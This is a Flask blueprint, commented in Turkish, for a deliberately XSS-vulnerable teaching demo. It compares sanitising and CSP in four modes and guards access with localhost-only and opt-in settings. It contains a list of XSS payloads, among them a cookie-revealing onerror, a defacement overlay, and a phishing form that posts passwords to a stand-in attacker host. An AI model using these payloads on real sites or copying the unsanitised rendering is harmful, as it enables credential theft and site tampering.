"""SUNUM DEMOSU: Kasıtlı olarak zafiyetli sayfalar.

!!! UYARI !!!
Bu modüldeki bazı sayfalar XSS'e BİLEREK açıktır. Amaç, savunma katmanlarının
neden gerekli olduğunu sunumda canlı göstermektir.

Üç kilit ile korunur:
  1. Varsayılan KAPALI. Sadece XSS_DEMO=1 ortam değişkeniyle açılır;
     kapalıyken bu blueprint hiç kaydedilmez (adresler 404 verir).
  2. Sadece yerel makineden (127.0.0.1 / ::1) gelen isteklere cevap verir.
     (Not: Bir reverse proxy arkasında tüm istekler 127.0.0.1'den gelir gibi
     görünür; demo modu böyle bir ortamda ASLA açılmamalıdır.)
  3. Saldırı girdisi URL'den ALINMAZ. Sadece veritabanındaki gerçek yorumlar
     gösterilir (stored XSS senaryosu). Böylece dışarıdan bir link ile
     tetiklenebilecek yeni bir reflected XSS açığı oluşmaz; yorum eklemek
     de giriş ve CSRF token gerektirir.

Karşılaştırma matrisi (aynı yorumlar, 4 farklı mod):
                     CSP KAPALI        CSP AÇIK
  nh3 KAPALI         zafiyetli         sadece-csp
  nh3 AÇIK           sadece-nh3        guvenli
"""
from flask import Blueprint, abort, flash, g, redirect, render_template, request, url_for

from . import db
from .models import Comment, Movie

bp = Blueprint("demo", __name__, url_prefix="/demo")

LOCAL_ADDRS = {"127.0.0.1", "::1"}

# mod adı -> (nh3 temizliği açık mı, CSP açık mı)
MODES = {
    "zafiyetli": {"sanitize": False, "csp": False,
                  "label": "Zafiyetli: nh3 yok, CSP yok",
                  "expect": "Payload'lar ÇALIŞIR (alert açılır, sayfa bozulur)."},
    "sadece-csp": {"sanitize": False, "csp": True,
                   "label": "Sadece CSP: nh3 yok, CSP var",
                   "expect": "Zararlı HTML sayfada var ama tarayıcı script ve inline "
                             "stilleri ENGELLER. F12 > Console'da CSP hatası görünür."},
    "sadece-nh3": {"sanitize": True, "csp": False,
                   "label": "Sadece nh3: nh3 var, CSP yok",
                   "expect": "Zararlı kısımlar sunucuda SİLİNİR; biçimlendirme kalır."},
    "guvenli": {"sanitize": True, "csp": True,
                "label": "Güvenli: nh3 + CSP (sitenin normal hali)",
                "expect": "İki katman birlikte: derinlemesine savunma."},
}

# Sunumda kopyalayıp yorum olarak yapıştırmak için hazır payload'lar.
# Bu liste sayfada {{ }} ile (autoescape) gösterilir, çalışmaz.
PAYLOADS = [
    ("Klasik script etiketi",
     "<script>alert('XSS: script etiketi')</script>"),
    ("Olay niteliği (onerror)",
     "<img src=x onerror=\"alert('XSS: onerror')\">"),
    ("SVG onload",
     "<svg onload=\"alert('XSS: svg onload')\"></svg>"),
    ("javascript: linki (tıklayınca çalışır)",
     "<a href=\"javascript:alert('XSS: javascript linki')\">Fragmanı izle</a>"),
    ("Çerez çalma denemesi (HttpOnly sayesinde oturum çerezi görünmez)",
     "<img src=x onerror=\"alert('Cerezler: ' + document.cookie)\">"),
    ("Sayfa tahrifatı (defacement, inline style)",
     "<div style=\"position:fixed;inset:0;background:#b00020;color:#fff;"
     "font-size:48px;display:flex;align-items:center;justify-content:center\">"
     "Bu site hacklendi!</div>"),
    ("Sahte giriş formu (oltalama/phishing)",
     "<form action=\"https://saldirgan.example/topla\"><b>Oturumunuz doldu.</b> "
     "<input name=\"sifre\" type=\"password\" placeholder=\"Şifrenizi girin\">"
     "<button>Giriş</button></form>"),
    ("Masum biçimlendirme (her modda görünmeli)",
     "<b>Harika</b> bir film, <i>kesinlikle</i> izleyin! "
     "<a href=\"https://www.imdb.com/\">IMDb</a>"),
]


# JavaScript kullanmayan saldırı: CSP'yi geçer, nh3 siler. Diğer payload'larla
# aynı filmde gösterilmez; sayfayı hemen yönlendirip demoyu bölerdi.
REDIRECT_PAYLOAD = (
    'Harika film! <meta http-equiv="refresh" content="0;url=/demo/yonlendirildi">'
)


@bp.before_request
def only_local():
    # GÜVENLİK: Demo sayfalarına ağdaki başka bir makineden erişilemez.
    if request.remote_addr not in LOCAL_ADDRS:
        abort(404)


@bp.route("/")
def index():
    movies = Movie.query.order_by(Movie.title).all()
    return render_template(
        "demo/index.html", movies=movies, modes=MODES,
        payloads=PAYLOADS + [("Yönlendirme (CSP engellemez, nh3 siler)", REDIRECT_PAYLOAD)],
    )


@bp.route("/film/<int:movie_id>/<mode>")
def movie(movie_id, mode):
    if mode not in MODES:
        abort(404)
    movie = db.session.get(Movie, movie_id) or abort(404)
    cfg = MODES[mode]
    if not cfg["csp"]:
        # Bu yanıtta CSP başlığı gönderilmez (security_headers.py bunu okur).
        g.csp_disabled = True
    return render_template("demo/film.html", movie=movie, mode=mode, cfg=cfg, modes=MODES)


@bp.route("/karsilastir/<int:movie_id>")
def compare(movie_id):
    """Ham girdi ile nh3 çıktısını yan yana gösterir (ikisi de escape edilmiş, güvenli)."""
    movie = db.session.get(Movie, movie_id) or abort(404)
    return render_template("demo/compare.html", movie=movie)


@bp.route("/yonlendirildi")
def redirected():
    """REDIRECT_PAYLOAD'un ziyaretçiyi götürdüğü zararsız sayfa."""
    return render_template("demo/redirected.html")


@bp.route("/sifirla", methods=["POST"])
def reset():
    # Sunumlar arasında temiz başlangıç için tüm yorumları siler.
    # POST + CSRF token gerektirir.
    Comment.query.delete()
    db.session.commit()
    flash("Tüm yorumlar silindi.")
    return redirect(url_for("demo.index"))
